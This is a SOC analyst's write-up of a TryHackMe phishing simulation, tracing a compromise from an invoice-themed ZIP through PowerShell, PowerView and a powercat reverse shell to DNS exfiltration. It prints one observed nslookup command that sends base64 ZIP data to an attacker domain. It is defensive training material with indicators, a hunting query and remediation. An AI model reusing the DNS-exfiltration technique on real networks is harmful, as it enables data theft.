# Phishing Unfolding: from inbox to DNS exfiltration

**Scenario:** TryHackMe SOC Simulator, "Phishing Unfolding" (live attack, 40 minutes), Microsoft Sentinel with email, firewall and Sysmon logs
**Date:** 2026-12-09 (all times UTC, from the log's event timestamp)

## Result

![Scenario score: 36 total alerts, 12 closed, 11 closed as true positive, 1 closed as false positive](../images/score-phishing-unfolding.png)

The run was timed at 40 minutes and had 36 alerts. I closed 12 of them (11 true positives and 1 false positive) and escalated the main intrusion. When time ran out, 24 alerts were still open. The lesson is at the end of this page.

## Summary

A phishing email delivered a ZIP containing a shortcut disguised as a PDF. Opening it ran PowerShell with the execution policy bypassed, which loaded PowerView for reconnaissance, opened a powercat reverse shell through ngrok, and sent zipped business documents out of the network hidden inside DNS queries. Host **win-3450**, user **michael.ascot**. Classified as a true positive and **escalated** for containment.

Alongside the attack, the queue contained noise from untuned rules, which had to be closed as false positives with evidence.

## Alert 1025–1034: Suspicious parent-child relationship (High) → True positive, escalated

Ten High alerts in the same minute. Each was one step of the same exfiltration, so they were investigated and reported together.

![Alert queue: ten High "Suspicious Parent Child Relationship" alerts at 01:46](../images/alert-queue.png)

**Alert 1025, as an example**

![Alert 1025: powershell.exe launching nslookup.exe with a base64 subdomain of haz4rdw4re.io](../images/dns-exfil-alert.png)

| Field | Value |
|---|---|
| Time | 2026-12-09 01:44:04 UTC |
| Source | Sysmon event 1 (process create) |
| Host | win-3450 |
| Parent | `powershell.exe` (PID 3728) |
| Process | `nslookup.exe` (PID 5520) |
| Command line | `"C:\Windows\system32\nslookup.exe" UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io` |
| Working directory | `C:\Users\michael.ascot\downloads\exfiltration\` |

**Reading the command line**

```
UEsDBBQAAAAIANigLlfVU3cDIgAAAI . haz4rdw4re . io
└───────── subdomain ─────────┘  └─ domain ──────┘
        (the stolen data)
```

- The attacker controls `haz4rdw4re.io` ("hazardware"), so their DNS server receives every query and reads the data out of the subdomain.
- The subdomain is base64. `UEsDB` is the base64 encoding of `PK\x03\x04`, the signature at the start of every ZIP file. Files were zipped and sent out in chunks, one DNS query per chunk, which explains ten alerts in one minute.
- PowerShell launching `nslookup` repeatedly means a script, not a person.

**Scope and the rest of the chain (Sentinel)**

```kql
tbl120982631_CL
| where * has "haz4rdw4re.io"
| sort by timestamp_s asc
```

The investigation tied the DNS chunks to earlier activity on the same host:

| Stage | Evidence |
|---|---|
| Delivery | Email "Important: Pending Invioce!" with `ImportantInvoice-Febrary.zip` |
| Execution | `invioce.pdf.lnk` extracted under `Temp1_ImportantInvoice-Febrary.zip\ImportantInvoice-Febrary\`; PowerShell run with `-ExecutionPolicy Bypass` |
| Discovery | `PowerView.ps1` |
| Command and control | powercat reverse shell to `2.tcp.ngrok.io:19282` |
| Collection | Documents staged as `exfilt8me.zip` |
| Exfiltration | Base64 ZIP chunks sent as DNS queries to `haz4rdw4re.io` |

The `haz4rdw4re.io` pattern and the `-ExecutionPolicy Bypass` PowerShell pattern were not found on other hosts, so the compromise appears limited to win-3450.

**Why escalate:** an active reverse shell gives the attacker hands-on control, and business documents left the network. Containment and forensics go beyond alert triage.

![Case report submitted in the simulator: true positive, escalated, with indicators and remediation](../images/escalation-report.png)

**Recommended remediation**

- Isolate win-3450 and preserve disk and memory evidence.
- Block `haz4rdw4re.io` and `2.tcp.ngrok.io` at DNS and firewall.
- Reset michael.ascot's credentials.
- Purge "Important: Pending Invioce!" from all mailboxes and check who else received it.
- Review the network share accessed before the "network drive disconnected" alert (1024) to establish which files left.

**Indicators** (spelling kept exactly as observed)

`haz4rdw4re.io`, `2.tcp.ngrok.io:19282`, `PowerView.ps1`, `exfilt8me.zip`, `ImportantInvoice-Febrary.zip`, `invioce.pdf.lnk`

## Alert 1000: Suspicious email from external domain (Low) → True positive, not escalated

Email from `eileen@trendymillineryco.me` to the shared mailbox `support@tryhatme.com`: an inheritance scam ("a long lost billionaire relative has left you their secret hat empire") asking for banking details "immediately". No link or attachment, so the attack depends on a reply.

The SOC lead's note on the rule ("still needs fine-tuning") warns that the rule is noisy. It does not make this alert benign: the content is fraud, so it is a true positive.

Remediation: block `trendymillineryco.me` at the email gateway, remove the message, and remind the support team never to share banking details by email.

## Alert 1001: Suspicious parent-child relationship (Low) → False positive

| Check | Observed | Normal? |
|---|---|---|
| Name | `TrustedInstaller.exe` (Windows Modules Installer) | Spelled correctly |
| Path | `C:\Windows\servicing\TrustedInstaller.exe` | Its genuine location |
| Parent | `services.exe` (Service Control Manager) | Expected parent of every Windows service |
| Arguments | None | Nothing unusual |

All four checks normal: false positive. Recommendation: tune the rule to exclude `services.exe` → `C:\Windows\servicing\TrustedInstaller.exe`.

The same review covered `TSTheme.exe -Embedding` (`-Embedding` means the process was started through COM, normal for this System32 binary) and `iexplore.exe` spawning `iexplore.exe` with `SCODEF`/`CREDAT` arguments (Internet Explorer's normal per-tab processes).

![Sysmon process-create event in Microsoft Sentinel: TSTheme.exe -Embedding from C:\Windows\system32 (tenant ID blurred)](../images/sentinel-sysmon-process.png)

## What I would do differently

- **Triage faster.** When time ran out, 24 of 36 alerts were still open. I spent too long on single alerts. Next time I'll close clear false positives in a few minutes each, using the four checks above, and handle related alerts as one batch, the way I did with 1025–1034.
- **Work by severity, then by time**, so the High alerts get attention first even when the queue grows during the attack.

## Sysmon event IDs used

| ID | Meaning |
|---|---|
| 1 | Process created |
| 3 | Network connection |
| 11 | File created |
| 22 | DNS query |
